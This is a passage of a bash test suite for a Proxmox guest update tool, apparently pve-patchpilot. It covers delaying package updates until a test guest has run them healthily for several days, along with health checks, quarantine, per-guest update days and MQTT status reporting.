eq "record (rpm): versions as dnf prints them (no epoch 0)" "bash,5.2-1.el10,1766000000;openssl-libs,1:3.2.2-16.el10,1766000001" \
   "$(grep -v '^#' "$TF/s/105.tsv" | grep -v -- '-$' | tr '\t\n' ',;' | sed 's/;$//')"
eq "record: nothing readable -> rc 1, the file stays" "1|same" "$(cp "$TF/s/105.tsv" "$TF/before"; tfrec "$TN" </dev/null; echo "$?|$(cmp -s "$TF/s/105.tsv" "$TF/before" && echo same)")"

# tfw NOW [WRITE] < pending -> "name:why(days until it may go in | - )" of what waits; test guest 105: TFLOOK TFGOOD TFSICK TFWELL (epochs)
tfw() { printf '%s\t%s\t%s\t%s\t\n' "${TFLOOK:-$1}" "${TFGOOD:-$1}" "${TFSICK:-0}" "${TFWELL:-0}" >"$TF/s/105.state"
        python3 -I "$TFP" wait "$TF/s" "${TFOS:-debian 13}" 110 3 "$1" "$TF/free" "${2:-0}" 105 |
            awk -F'\t' -v n="$1" '{d = $3 > 0 ? sprintf("%.1f", ($3 - n) / 86400) : "-"; printf "%s%s:%s(%s)", (NR > 1 ? " " : ""), $1, $4, d}'; }
tfs() { { printf '#os debian 13\n#label CT105\n#looked %s\n' "$1"; shift; printf '%s\t%s\t%s\n' "$@"; } >"$TF/s/105.tsv"; }
: >"$TF/free"; D=86400
tfs "$TN" libq 2.0 "$((TN - D))" libold 1.0 "$((TN - 90 * D))"
eq "installed on the test guest for a day -> waits two more"        "libq:age(2.0)" "$(echo "libq 2.0" | tfw "$TN")"
eq "a package no test guest has doesn't wait"                       ""              "$(echo "nginx 1.27" | tfw "$TN")"
eq "...and its other architecture with it"                             "libq:age(2.0) libq:i386:age(2.0)" "$(printf 'libq 2.0\nlibq:i386 2.0\n' | tfw "$TN")"
eq "another OS release: nothing waits"                              ""              "$(echo "libq 2.0" | TFOS="debian 12" tfw "$TN")"
eq "the third night (a run that starts earlier than the first did)" ""              "$(echo "libq 2.0" | tfw "$((TN + 2 * D - 3000))")"
eq "the second night: not yet"                                      "libq:age(1.0)" "$(echo "libq 2.0" | tfw "$((TN + D))")"
echo libq >"$TF/free"; eq "a security update doesn't wait" "" "$(echo "libq 2.0" | tfw "$TN")"; : >"$TF/free"
eq "not healthy since it got it -> waits"                           "libq:sick(-)"  "$(echo "libq 2.0" | TFSICK=$((TN + 2 * D)) TFGOOD=$((TN + D)) tfw "$((TN + 4 * D))")"
eq "not healthy, but only after the three days -> goes ahead"       ""              "$(echo "libq 2.0" | TFSICK=$((TN + 5 * D)) TFGOOD=$((TN + 4 * D)) tfw "$((TN + 5 * D))")"
eq "it was not healthy, and was repaired today -> its days start again" "libq:age(3.0)" "$(echo "libq 2.0" | TFWELL=$((TN + 5 * D)) tfw "$((TN + 5 * D))")"
eq "installed there, then the test guest was stopped -> doesn't count as tested" "libq:unseen(-9.0)" "$(echo "libq 2.0" | TFLOOK=$TN TFGOOD=$TN tfw "$((TN + 9 * D))")"
eq "the test guest hasn't got it yet"                               "libold:missing(-)" "$(echo "libold 1.1" | tfw "$TN")"
rm -f "$TF/s/waiting.tsv"
echo "libold 1.1" | tfw "$((TN + 600))" 1 >/dev/null
eq "waiting.tsv: guest, name, since, version, since, not coming since, seen" "110,libold,$((TN + 600)),1.1,$((TN + 600)),$((TN + 600)),$((TN + 600))" "$(tr '\t' ',' <"$TF/s/waiting.tsv")"
eq "not offered to the test guest, but it hasn't looked since"      "libold:missing(-)" "$(echo "libold 1.1" | tfw "$((TN + D))")"
tfs "$((TN + D))" libold 1.0 "$((TN - 90 * D))"
eq "...it has looked since: its sources don't have that version -> doesn't wait" "" "$(echo "libold 1.1" | tfw "$((TN + D + 600))")"
eq "...a newer version, first seen tonight -> waits"                "libold:missing(-)" "$(echo "libold 1.2" | tfw "$((TN + D + 600))")"
tfs "$((TN + D))" libold 1.0 "$((TN - 90 * D))" libold '*' -
eq "on hold in the test guest -> waits, however long"               "libold:missing(-)" "$(echo "libold 1.1" | tfw "$((TN + 5 * D))")"
tfs "$((TN + D))" libold 1.0 "$((TN - 90 * D))" libold 1.1 -
eq "offered there, not installed (rolled back, quarantined) -> waits" "libold:missing(-)" "$(echo "libold 1.1" | tfw "$((TN + 5 * D))")"
# a package with a new version every other day
printf '110\tlibq\t%s\t2.2\t%s\t0\t%s\n111\tlibz\t%s\t1\t%s\t0\t%s\n' "$((TN - 6 * D))" "$((TN - 2 * D))" "$((TN - D))" "$TN" "$TN" "$TN" >"$TF/s/waiting.tsv"
tfs "$TN" libq 2.3 "$((TN - D))"
eq "new versions again and again: after twice the days it goes ahead" "" "$(echo "libq 2.3" | tfw "$TN" 1)"
eq "...and then starts from zero; other guests' lines stay" "111 libz" "$(cut -f1,2 "$TF/s/waiting.tsv" | tr '\t' ' ' | paste -sd'|')"
printf '110\tlibq\t%s\t2.2\t%s\t0\t%s\n' "$((TN - 6 * D))" "$((TN - 2 * D))" "$((TN - D))" >"$TF/s/waiting.tsv"
eq "...but not from one that was repaired two days ago" "libq:age(2.0)" "$(echo "libq 2.3" | TFWELL=$((TN - 2 * D)) tfw "$TN")"
eq "...not from a test guest that isn't healthy"  "libq:sick(-)" "$(echo "libq 2.3" | TFSICK=$TN TFGOOD=$((TN - D)) tfw "$TN")"
eq "a dry run changes no state" "same" "$(cp "$TF/s/waiting.tsv" "$TF/before"; echo "libq 2.9" | tfw "$TN" 0 >/dev/null; cmp -s "$TF/s/waiting.tsv" "$TF/before" && echo same)"
tft() { printf '%s\t1\t%s\t%s\t%s\t0\n' "$@" | TZ=UTC python3 -I "$TFP" text; }
eq "report: until a day"  "2 package(s) for test guest CT105, until 2025-12-26" "$(tft a $((TN + 2 * D)) age CT105 b $((TN + 2 * D)) age CT105)"
eq "report: several days" "2 package(s) for test guest CT105, until 2025-12-25 (the last ones 2025-12-27)" "$(tft a $((TN + D)) age CT105 b $((TN + 3 * D)) age CT105)"
eq "report: mixed"        "4 package(s) for test guests CT105, VM901: 1 until 2025-12-25, 1 not installed there yet, 1 until healthy again, 1 last looked at 2025-12-23" \
   "$(tft a $((TN + D)) age CT105 b 0 missing CT105 c 0 sick VM901 d $((TN - D)) unseen CT105)"
eq "report: nothing"      "" "$(python3 -I "$TFP" text </dev/null)"

# the step in the pipeline: what is left of the pending list
tfstep() { # PM MODE -> pending|sec|SEC_HELD|OS_ONLY|MAJOR_TARGETS|names in the pending list|WAITS
    ( RUN_DIR=$TF/run; TF_DIR=$TF/s; TEST_DAYS=3; GL=CT; DRY_RUN=1; OS_UPDATE=$2; pending=$3; sec=$4; SEC_HELD=""; WAITS=""; OS_ONLY=""
      log() { :; }; gsh() { echo "debian 13"; }; tf_wait 110 "$1"
      echo "$pending|$sec|$SEC_HELD|$OS_ONLY|${MAJOR_TARGETS:-}|$(cut -d' ' -f1 "$RUN_DIR/pend.110" | paste -sd' ')|${WAITS%%,*}" ); }
mkdir -p "$TF/run"; echo 105 >"$TF/run/testguests"; NOWS=$(date +%s)
printf '%s\t%s\t0\t\n' "$NOWS" "$NOWS" >"$TF/s/105.state"
tfs "$NOWS" libq 2.0 "$((NOWS - 60))" libsec 3.1 "$((NOWS - 60))" nano 8.0 "$((NOWS - 90 * D))"; rm -f "$TF/s/waiting.tsv"
tfsim() { printf 'Inst libq [1.0] (2.0 Debian:13.2/stable [amd64])\nInst libnew (1.0 Debian:13.2/stable [amd64])\nInst libsec [3.0] (3.1 Debian-Security:13/stable-security [amd64])\nInst redis [7.0] (7.2 Debian:13.2/stable [amd64])\n' >"$TF/run/sim.110"
          apt_sim_pkgs <"$TF/run/sim.110" >"$TF/run/pend.110"; }
tfsim; eq "apt: libq waits; the security update and what the test guest doesn't have go in, by name" "2|1||libsec redis||libsec redis|1 package(s) for test guest CT105" "$(tfstep apt-get 1 4 1)"
tfsim; eq "...TEST_SECURITY=1: that waits too, and stays counted" "1|0|1|redis||redis|2 package(s) for test guest CT105" "$(TEST_SECURITY=1 tfstep apt-get 1 4 1)"
tfsim; eq "...security updates only: nothing waits, nothing changes" "1|1|||" "$(tfstep apt-get security 1 1 | cut -d'|' -f1-5)"
tfsim; eq "...security updates only, TEST_SECURITY=1: nothing left"  "0|0|1|-|" "$(TEST_SECURITY=1 tfstep apt-get security 1 1 | cut -d'|' -f1-5)"
printf 'hold\tnginx\t1:1.24-1\t2:1.26-1\t1:1.24-2\tr\tx\nhold\tnode\t0:18-1\t0:20-1\t0:18-2\tr\tx\n' >"$TF/run/majors.110"; : >"$TF/run/sim.110"
tfs "$NOWS" nginx 1:1.24-2 "$((NOWS - 60))"; echo "bash 5.3" >"$TF/run/pend.110"
eq "dnf: a held major's same-major version waits like any other" "2|0||bash|node-18-2|bash|1 package(s) for test guest CT105" \
   "$(security_pkgs() { :; }; MAJOR_TARGETS="nginx-1:1.24-2 node-18-2" tfstep dnf 1 3 0)"
tfa() { ( RUN_DIR=$TF/run; NO_WAIT=${3:-0}; TEST_DAYS=${4:-3}; tf_applies "$1" "$2" && echo waits || echo no ); }
eq "who waits: apt and dnf guests; not a test guest, not Alpine, not with --no-wait or TEST_DAYS=0" "waits waits no no no no" \
   "$(echo "$(tfa 110 apt-get) $(tfa 110 dnf) $(tfa 105 apt-get) $(tfa 110 apk) $(tfa 110 apt-get 1) $(tfa 110 apt-get 0 0)")"

# the update itself, with an apt-get that writes down what it is asked to do
mkdir -p "$TF/bin"
printf '#!/bin/sh\necho "apt-get $*" >>"$TFLOG"\ncase "$*" in *"-s full-upgrade"*) held=$(cat "$TFLOG.held" 2>/dev/null); for p in libq libsec redis; do case " $held " in *" $p "*) ;; *) [ "$p" = redis ] && [ -n "$held" ] || echo "Inst $p [1] (2 Debian:13.2/stable [amd64])" ;; esac; done ;; esac\n' >"$TF/bin/apt-get"
printf '#!/bin/sh\ncase $1 in hold) echo "$2" >>"$TFLOG.held" ;; unhold) : >"$TFLOG.held" ;; *) exit ;; esac\necho "apt-mark $*" >>"$TFLOG"\n' >"$TF/bin/apt-mark"; chmod +x "$TF/bin"/*
tfup() { ( export TFLOG=$TF/log; : >"$TFLOG"; rm -f "$TFLOG.held"; log() { :; }; gsh() { shift; local s=$1; shift; PATH=$TF/bin:$PATH sh -c "$s" sh "$@"; }
           OS_ONLY=$1 os_update 110 apt-get "$2" "${3:-}" >/dev/null 2>&1; echo "rc=$?"; grep -oE '(install --only-upgrade|full-upgrade|autoremove|hold|unhold).*' "$TFLOG" | grep -v '^full-upgrade$' | paste -sd';' ) | paste -sd' '; }
eq "apt, OS_ONLY: downloaded, then installed by name, then autoremove" "rc=0 install --only-upgrade libsec redis;install --only-upgrade libsec redis;autoremove" "$(tfup "libsec redis" 1)"
eq "apt, OS_ONLY in security mode: no autoremove (as without it)"      "rc=0 install --only-upgrade libsec;install --only-upgrade libsec" "$(tfup "libsec" security)"
eq "apt, OS_ONLY: a quarantined package keeps back what needs it (redis): not asked for by name" \
   "rc=0 hold libq;install --only-upgrade libsec;install --only-upgrade libsec;autoremove;unhold libq" "$(tfup "libq libsec redis" 1 libq)"
eq "apt, nothing may go in: nothing is run"  "rc=0 "  "$(tfup - 1)"
eq "apt, no OS_ONLY: a full upgrade as always" "rc=0 autoremove" "$(tfup "" 1 | sed 's/ -d.*full-upgrade;/ /')"
eq "dnf, OS_ONLY: by name, quarantined ones left out" "dnf -y upgrade libsec redis --exclude=libq" "$(OS_ONLY="libq libsec redis" ou 1 dnf 1 libq | sed 's/ -C//')"
eq "dnf, only a held major's target" "dnf -y upgrade -C nginx-1.2" "$(OS_ONLY=- MAJOR_TARGETS=nginx-1.2 MAJOR_EXCLUDE=nginx ou 1 dnf 1)"
eq "rehearsal: downloads the same ones" "-d install --only-upgrade libsec redis|-d full-upgrade|--downloadonly libsec redis" \
   "$(gsh() { grep -oE -- '(-d|--downloadonly) .*|--downloadonly$' <<<"$2" >&3; }; APPS=(); { OS_ONLY="libsec redis" rh_prefetch 1 apt-get; OS_ONLY="" rh_prefetch 1 apt-get; OS_ONLY="libsec redis" rh_prefetch 1 dnf; } 3>&1 | sed 's/ *$//' | paste -sd'|')"

# a test guest's health: against the last healthy night
tfh() { ( RUN_DIR=$TF/hr; TF_DIR=$TF/hs; rm -rf "$RUN_DIR"; mkdir -p "$RUN_DIR"; GL=CT; name=web; RETRY_WAIT=0; FINGERPRINT=1; CHECKS=(); APPS=(); CANARIES=(); DRY_RUN=${TFDRY:-0}
          log() { [[ $1 == *"test guest"* ]] && echo "L$1"; }; notice() { echo "N $1"; }; g_status() { echo running; }; g_ip() { :; }
          g_failed_units() { printf '%s\n' ${TFU:-}; }; fp_take() { printf '%s\n' "${TFFP[@]}"; }; gsh() { shift 2; for x in "$@"; do [[ " ${TFGONE:-} " == *" ${x#* } "* ]] && echo "$x"; done; }
          g_failed_units 105 | sed '/^$/d' >"$RUN_DIR/base.105"; fp_take 105 >"$RUN_DIR/fp.105"
          tf_health 105 web; awk -F'\t' '{print "S " ($1 > 0) ($2 > 0) ($3 > 0) ($4 > 0) " " $5}' "$TF_DIR/105.state" 2>/dev/null ) | sed 's/ *$//' | paste -sd'|'; }
TFFP=("svc app.service" "svc old.service" "ctr db" "port 80 app any" "port 81 old any" "port 6010 sshd-session lo"); rm -rf "$TF/hs"
eq "health: the first night is the measure, also with a failed unit" "S 1100" "$(TFU="known.service" tfh)"
eq "health: ports of ssh sessions are not remembered" "0" "$(grep -c 6010 "$TF/hs/105.fp")"
TFFP=("svc app.service" "svc old.service" "ctr db" "port 80 app any" "port 81 old any")
eq "health: as before -> healthy"   "S 1100" "$(TFU="known.service" tfh)"
TFFP=("svc app.service" "ctr db" "port 80 app any")
eq "health: a service that was switched off is no failure, nor is its port" "L  test guest: removed, switched off or finished since the last run: old.service|S 1100" "$(TFGONE="old.service" tfh)"
cp -r "$TF/hs" "$TF/hs.keep"; TFFP=("svc app.service" "ctr db" "port 80 app any" "port 8000 python3 any" "http 8000 ok" "hand 8000"); tfh >/dev/null
TFFP=("svc app.service" "ctr db" "port 80 app any")
eq "health: a program started by hand isn't missed the next night" "S 1100" "$(tfh)"
rm -rf "$TF/hs"; mv "$TF/hs.keep" "$TF/hs"
# TF_REMOVED_SH with a docker that says STATUS:EXIT-CODE:RESTART-POLICY for its container
tfrm() { ( docker() { [ -n "$DK" ] && echo "$DK"; }; export -f docker; DK=$1 bash -c "$TF_REMOVED_SH" sh "ctr job" ) | paste -sd'|'; }
eq "health: a container that finished its work or was removed counts like one switched off; one that stopped otherwise doesn't" "ctr job|ctr job|ctr job||||" \
   "$(tfrm "")|$(tfrm exited:0:no)|$(tfrm exited:0:on-failure)|$(tfrm exited:0:always)|$(tfrm exited:137:no)|$(tfrm restarting:0:no)|$(tfrm running:0:no)"
TFFP=("svc app.service" "port 80 app any")
eq "health: a container that is still there but stopped -> not healthy, and it waits for your OK" \
   "L  test guest: NOT healthy: container db no longer running|N test-guest:105:T|S 1110 container db no longer running" "$(tfh | sed -E 's/(test-guest:105:)[0-9]+/\1T/')"
eq "health: a dry run says so and changes nothing" "L  test guest: container db no longer running|same" "$(cp "$TF/hs/105.state" "$TF/before"; echo "$(TFDRY=1 tfh | cut -d'|' -f1)|$(cmp -s "$TF/hs/105.state" "$TF/before" && echo same)")"
TFS1=$(cut -f3 "$TF/hs/105.state"); printf '1\ttest-guest\t105\t%s\tcli\n' "$TFS1" >"$PP_STATE_DIR/approved.tsv"
eq "health: approved -> this is the measure from now on" "L  test guest: accepted as it is now (pve-patchpilot approve): container db no longer running|S 1100;S 1100;0" "$(tfh);$(tfh);$(grep -c . "$PP_STATE_DIR/approved.tsv")"
rm -f "$PP_STATE_DIR/approved.tsv"
eq "health: a new failed unit" "S 1110 new failed units: bad.service" "$(TFU="bad.service" tfh | tr '|' '\n' | grep '^S')"
eq "health: repaired -> its days start again, from now on as before" "L  test guest: healthy again; its 3 days start again|S 1101;S 1101" "$(tfh);$(tfh)"

# ...and what the second check found on it: TF2 = what only it can see now ("" = nothing), TF2H = what the health check says in
# it, TF2ROLL=1: rolled back since
TFFP=("svc app.service" "port 80 app any"); rm -rf "$TF/hs"; tfh >/dev/null   # (one healthy night)
tf2() { ( SECOND_DIR=$TF/second; second_tasks() { [ "${TF2ROLL:-0}" = 0 ] || echo rolled-back; }
          second_guest() { [ -z "${TF2H:-}" ] || echo "$TF2H" >"$RUN_DIR/problems.$1"
              [ -z "${TF2:-}" ] || { printf 'svc\ta\t%s\n' "$TF2" >"$RUN_DIR/found.$1"; echo "$TF2" >>"$RUN_DIR/problems.$1"; }
              [ -s "$RUN_DIR/problems.$1" ] || second_done "$1" "${TF2SKIP:-ok}" x; }
          SECOND_CHECK=${TF2ON:-1}; tfh ) | sed -E 's/(test-guest:105:)[0-9]+/\1T/'; }
tf2rec() { mkdir -p "$TF/second/105"; echo "{\"end\": $1}" >"$TF/second/105/info.json"; rm -f "$TF/second/105/result.json"
           [ -z "${2:-}" ] || echo "{\"result\": \"$2\", \"text\": \"lost: x; ${3:-}\", \"own\": \"${3:-}\"}" >"$TF/second/105/result.json"; }
TFL="L  test guest: the second check found a problem; looking again"; TFC="second check: service a keeps crashing"
tf2rec 5 ok; eq "health, second check: found nothing" "S 1100" "$(tf2)"
tf2rec 5 problem ""; eq "health, second check: a service it misses is for the nightly check to judge (switched off on purpose?)" "S 1100" "$(tf2)"
tf2rec 5 problem "service a keeps crashing"
eq "health, second check: a dry run says it, without looking again" "L  $TFC" "$(TFDRY=1 TF2="something else" tf2 | cut -d'|' -f1 | sed 's/test guest: //')"
eq "health, second check: a problem that is still there -> not healthy" "$TFL|L  test guest: NOT healthy: $TFC|N test-guest:105:T|S 1110 $TFC" "$(TF2="service a keeps crashing" tf2)"
cp -r "$TF/hs" "$TF/hs.bad"; cp -r "$TF/second" "$TF/second.bad"
tf2bad() { rm -rf "$TF/hs" "$TF/second"; cp -r "$TF/hs.bad" "$TF/hs"; cp -r "$TF/second.bad" "$TF/second"; }
eq "health, second check: repaired -> its days start again" "$TFL|L  test guest: healthy again; its 3 days start again|S 1101;S 1101" "$(tf2);$(tf2)"
tf2bad
eq "health, second check: ...also if it still misses a service" "$TFL|L  test guest: healthy again; its 3 days start again|S 1101;S 1101" "$(TF2H="lost: service x" tf2);$(TF2H="lost: service x" tf2)"
tf2bad; tf2rec 9999999999 ok
eq "health, second check: updated since, now it can't tell any more -> it stays, night after night" "L  test guest: NOT healthy: $TFC|N test-guest:105:T|S 1110 $TFC;1" "$(tf2);$(tf2 | grep -c "S 1110 $TFC")"
eq "health, second check: ...until you roll it back" "L  test guest: healthy again; its 3 days start again|S 1101" "$(TF2ROLL=1 tf2)"
tf2bad
eq "health, second check: rolled back by a run, not by you: that solves nothing" "$TFL|L  test guest: NOT healthy: $TFC|N test-guest:105:T|S 1110 $TFC" "$(TF2SKIP=skipped tf2)"
tf2bad; tf2rec 5 ok
eq "health, second check: you had it look again (second-check --guest): fine" "L  test guest: healthy again; its 3 days start again|S 1101" "$(tf2)"
tf2bad; tf2rec 9999999999
eq "health, second check: switched off for this guest (SECOND_CHECK=0)" "L  test guest: healthy again; its 3 days start again|S 1101" "$(TF2ON=0 tf2)"
tf2bad; printf '1\ttest-guest\t105\t%s\tcli\n' "$(cut -f3 "$TF/hs/105.state")" >"$PP_STATE_DIR/approved.tsv"
eq "health, second check: approved -> settled, also for the second check" "$TFL|L  test guest: accepted as it is now (pve-patchpilot approve): $TFC|S 1100;S 1100" "$(TF2="service a keeps crashing" tf2);$(TF2="service a keeps crashing" tf2)"
rm -f "$PP_STATE_DIR/approved.tsv"; unset -f tf2 tf2rec tf2bad

# stuck, doctor, quarantine by hand, displays
tfst() { ( RUN_DIR=$TF/run; TEST_DAYS=3; notice() { echo "$1|$2"; }; printf "CT$1\tlibq\t2\t0\tmissing\tCT105\t$((NOWS - $2 * D))\n" >"$RUN_DIR/tfstuck"; [ -n "${3:-}" ] && printf "CT111\tlibq\t2\t0\tmissing\tCT105\t$((NOWS - $3 * D))\n" >>"$RUN_DIR/tfstuck"; tf_stuck_notice ); }
eq "waiting for a test guest that doesn't get it: said after a week more" "|test-stuck:CT105" "$(tfst 110 9)|$(tfst 110 10 11 | cut -d'|' -f1)"
eq "...with the package and who waits for it" "libq (CT110, CT111)" "$(tfst 110 10 11 | grep -oE 'days: [^.]*' | sed 's/^days: //')"
tfd() { ( TF_DIR=$TF/s; TEST_LIST="105"; TEST_DAYS=3; gsh() { echo "${TFO:-debian 13}"; }; detect_pm() { echo "${TFPM:-apt-get}"; }; tf_doctor "$@"; echo "$TF_NOTE|${TF_ISSUE%%:*}" ); }
printf '#os debian 13\n' >"$TF/s/105.tsv"; printf '1\t1\t0\t0\t\n' >"$TF/s/105.state"
eq "doctor: a test guest that is fine, one that waits for it, one without a test guest" ", test guest|;, test guest: CT105|;, no test guest for ubuntu 24.04|" "$(tfd 105 running auto 1);$(tfd 110 running auto 1);$(TFO="ubuntu 24.04" tfd 111 running auto 1)"
eq "doctor: test guests that can't test anything" "it is a test guest, but excluded|it is a test guest, but stopped|it is a test guest, but notify-only|it is a test guest, but gets security updates only|it is a test guest, but only the packages of apt and dnf/yum guests can wait" \
   "$({ tfd 105 running exclude 1; tfd 105 stopped auto 1; tfd 105 running notify 1; tfd 105 running auto security; TFPM=apk tfd 105 running auto 1; } | cut -d'|' -f2 | paste -sd'|')"
printf '9\t5\t7\t0\tnew failed units: bad.service\n' >"$TF/s/105.state"
eq "doctor: a test guest that isn't healthy" "1" "$(TF_DIR=$TF/s TEST_LIST=105; detect_pm() { echo apt-get; }; tf_doctor 105 running auto 1; grep -c 'no longer as healthy.*waits on the other guests: new failed units: bad.service (pve-patchpilot held)' <<<"$TF_ISSUE")"
tfq() { ( PP_STATE_DIR=$TF/q; mkdir -p "$PP_STATE_DIR"; log() { :; }; die() { echo "$1"; exit 1; }; g_status() { echo running; }; g_name() { echo web; }; detect_pm() { echo apt-get; }; gsh() { echo 1.7.27-1; }; pending_pkgs() { echo "containerd.io 1.7.28-2"; }
          rm -f "$PP_STATE_DIR/quarantine.tsv"; quarantine_add "$@" 2>&1 | tail -n 1; cut -f1-3,5 "$PP_STATE_DIR/quarantine.tsv" 2>/dev/null | tr '\t' ' ' ) | paste -sd'|'; }
eq "quarantine add: the update that is waiting" "CT105 has 1.7.27-1; its next update would be 1.7.28-2|apt containerd.io 1.7.28-2 CT105 web" "$(tfq 105 containerd.io)"
eq "quarantine add: this version" "CT105 has it installed; to go back to the state before its last update: pve-patchpilot rollback 105|apt containerd.io 1.7.27-1 CT105 web" "$(tfq 105 containerd.io=1.7.27-1)"
eq "Notes: what waits, and not 'up to date'" "**pve-patchpilot** ✅ updates wait for a test guest · w|- waiting: 3 package(s) for test guest CT105, until 2026-12-27" \
   "$(notes_block 'ct=110 name=x status=ok pkgs=0 sec=0 apps="" waits="3 package(s) for test guest CT105, until 2026-12-27"' w '' | sed -n '2p;/^- waiting/p' | paste -sd'|')"
eq "status: what waits" "1" "$(mkdir -p "$TF/st/guests"; echo '{"finished": "2026-12-24T03:40:00+0100", "results": [{"ct": "110", "name": "x", "status": "ok", "waits": "3 package(s) for test guest CT105, until 2026-12-27"}]}' >"$TF/st/guests/110.json"
      printf '110\tCT\tx\trunning\t\t0\n' | status_render "$TF/st" | grep -c -- '-> waiting: 3 package(s) for test guest CT105, until 2026-12-27')"
eq "patch debt: security updates that wait for a test guest (TEST_SECURITY=1)" "waiting for a test guest|held: quarantined" \
   "$(for x in 'waits="1 package(s) for test guest CT105"' 'held="libq=2" waits="1 package(s) for test guest CT105"'; do rm -f "$TF/debt"; printf 'ct=104 name=old status=ok pkgs=0 sec=0 sec_held=1 %s\n' "$x" >"$TF/res"
      patch_debt "$TF/res" "$TF/debt" "$TN" 14 >/dev/null; patch_debt "$TF/res" "$TF/debt" "$((TN + 15 * D))" 14 | grep -oE '\([a-z: ]+\);' | tr -d '();'; done | paste -sd'|')"
printf '#!/bin/sh\nprintf "Inst libq [1] (2 Debian:13.2/stable [amd64])\\nInst libsec [1] (2 Debian:13.2/stable [amd64])\\n"\n' >"$TF/bin/apt-get"
printf '#!/bin/sh\n:\n' >"$TF/bin/apt-cache"; printf '#!/bin/sh\necho 1\n' >"$TF/bin/dpkg-query"; chmod +x "$TF/bin"/*
eq "security radar: only what tonight's update brings" "libq,libsec|libsec" \
   "$(for x in "" " libq "; do PATH=$TF/bin:$PATH sh -c "$RADAR_PKGS_APT_SH" sh "$x" | grep -v '^@@' | cut -d' ' -f1 | paste -sd,; done | paste -sd'|')"
eq "quarantine add: no guest, no name -> usage" "1 1" "$(tfq containerd.io | grep -c usage) $(tfq 105 | grep -c usage)"
rm -rf "$TF"

echo "== update days (updatedays.sh)"
eq "days: one, a range, a mix, around the weekend, none" "6|12345|126|1567|" "$(for d in Sat Mon-Fri "tue, SAT,Mon" Fri-Mon ""; do ud_norm "$d"; echo; done | paste -sd'|')"
eq "days: their names" "Mon, Tue, Sat|" "$(ud_names 126)|$(ud_names "")"
eq "days: the next one: today, in two days, next week, the year after; every day" \
   "Thu 2026-12-31 03:39|Sat 2027-01-02 03:39|Wed 2027-01-06 03:39|Thu 2026-12-31 03:39|" \
   "$(for d in Thu Sat Wed ""; do ud_next "Thu 2026-12-31 03:39" "$d"; echo; done | paste -sd'|')|$(ud_next "" Sat)"
udc() { python3 -I "$LIB/ppconf.py" "$1" <(printf 'UPDATE_DAYS=%s\n' "$2") 2>&1 | sed 's/.*: //'; }
eq "days: what the config accepts" "UPDATE_DAYS=Sat|UPDATE_DAYS='Mon-Fri, sun'|UPDATE_DAYS=''" "$(udc guest Sat)|$(udc guest '"Mon-Fri, sun"')|$(udc global '""')"
eq "days: what it refuses" "3" "$(for d in Saturday 6 "'Sat;Sun'"; do udc guest "$d"; done | grep -c 'every day), got')"
UD=$(mktemp -d); mkdir "$UD/guests.d"; echo 'UPDATE_DAYS="Sat"' >"$UD/guests.d/102.conf"; printf 'UPDATE_DAYS=Sat\nMODE=notify\n' >"$UD/guests.d/103.conf"
echo 'UPDATE_DAYS=Someday' >"$UD/guests.d/104.conf"; echo 'UPDATE_DAYS=Mon-Sun' >"$UD/guests.d/105.conf"; echo 'UPDATE_DAYS=Sat' >"$UD/guests.d/106.conf"
udf() { ( PP_CONF_DIR=$UD; UPDATE_DAYS=${2:-}; g_label() { echo CT; }; g_name() { echo web; }; g_tags() { [ "$1" != 106 ] || echo patchpilot-exclude; }
          log() { echo "$*" >>"$UD/log"; }; ud_filter "$1" 101 102 103 104 105 106 | paste -sd' ' ); }
eq "days: Thursday: 102 waits; not one that is never changed, one with a config error, or one for every day" "101 103 104 105 106" "$(udf 4)"
eq "days: ...and the log says so" "CT102 web: not today, it is updated on Sat (now: pve-patchpilot guests --guest 102)" "$(cat "$UD/log" 2>/dev/null)"
eq "days: Saturday: all of them" "101 102 103 104 105 106" "$(udf 6)"
eq "days: for all guests, and one that has its own" "103 104 105 106|101 102 103 104 105 106" "$(udf 4 Sun)|$( (echo 'UPDATE_DAYS=Sun' >"$UD/guests.d/102.conf"; udf 7 Sun) )"
eq "days: status shows them, for a running guest" "1|0" \
   "$(printf '102\tCT\tweb\trunning\t\t0\tMon, Sat\n' | status_render "$UD" | grep -c -- '-> updated on: Mon, Sat')|$(printf '102\tCT\tweb\tstopped\t\t0\tSat\n' | status_render "$UD" | grep -c -- 'updated on')"
son() { ( PP_CONF_DIR=$UD; SECOND_CHECK=$1; second_on && echo on || echo off ); }
eq "second check: off by default" "0 off" "$( (. "$LIB/common.sh"; echo "$SECOND_CHECK") 2>/dev/null) $(son 0)"
echo 'SECOND_CHECK=1   # only here' >>"$UD/guests.d/102.conf"
eq "second check: on for one guest, or for all" "on on" "$(son 0) $(rm "$UD/guests.d/102.conf"; son 1)"

echo "== Home Assistant (mqtt.py, mqtt.sh)"
MQ=$(mktemp -d); mkdir -p "$MQ/guests" "$MQ/second/104"
mqg() { printf '{"started": "2026-12-31T03:35:00+0100", "results": [%s]}' "$2" >"$MQ/guests/$1.json"; }
mqg 101 '{"ct": "101", "name": "web", "status": "updated", "pkgs": "12"}'; mqg 102 '{"vm": "102", "name": "db", "status": "failed", "reason": "no space"}'
mqg 103 '{"ct": "103", "name": "off", "status": "excluded"}'; mqg 104 '{"ct": "104", "name": "app", "status": "ok"}'; mqg 105 '{"ct": "105", "name": "deleted", "status": "failed"}'
echo '{"result": "problem", "text": "disk full"}' >"$MQ/second/104/result.json"
NOWM=$(date +%s); mqh() { printf '%s\t%s\t%s\t%s\tk\t%s\t%s\tCT%s x\tCT%s x: %s // more\n' "$1" "$2" "$3" "$4" "$NOWM" "$NOWM" "$3" "$3" "$5"; }
{ mqh aaaaaa major 101 v2 "waits"; mqh bbbbbb major 101 v3 "approved"; mqh cccccc pin 102 v4 "snoozed"; } >"$MQ/held.tsv"
printf '%s\tmajor\t101\tv3\tcli\n' "$NOWM" >"$MQ/approved.tsv"; printf 'cccccc\t%s\t-\n' "$((NOWM + 999))" >"$MQ/snoozed.tsv"
mqs() { python3 -I "$LIB/mqtt.py" show "$MQ" "${2:-pve}" 14 "101 102 103 104"; }
mqv() { mqs | grep -A1 "^pve-patchpilot/pve/$1\$" | tail -n 1 | python3 -I -c "import json, sys; d = json.load(sys.stdin); print($2)"; }
eq "mqtt: problems: a failed guest, one the second check found; not one that is gone" "ON ['VM102 db: failed: no space', 'CT104 app: second check: disk full']" "$(mqv state 'd["problem"], d["problems"]')"
eq "mqtt: what waits: not what is approved or snoozed" "1 ['CT101 x: waits']" "$(mqv state 'd["waiting"], d["waiting_items"]')"
eq "mqtt: a guest" "updated {'last_run': '2026-12-31T03:35:00+01:00', 'packages': '12'}" "$(mqv guest/101 'd["status"], d["attributes"]')"
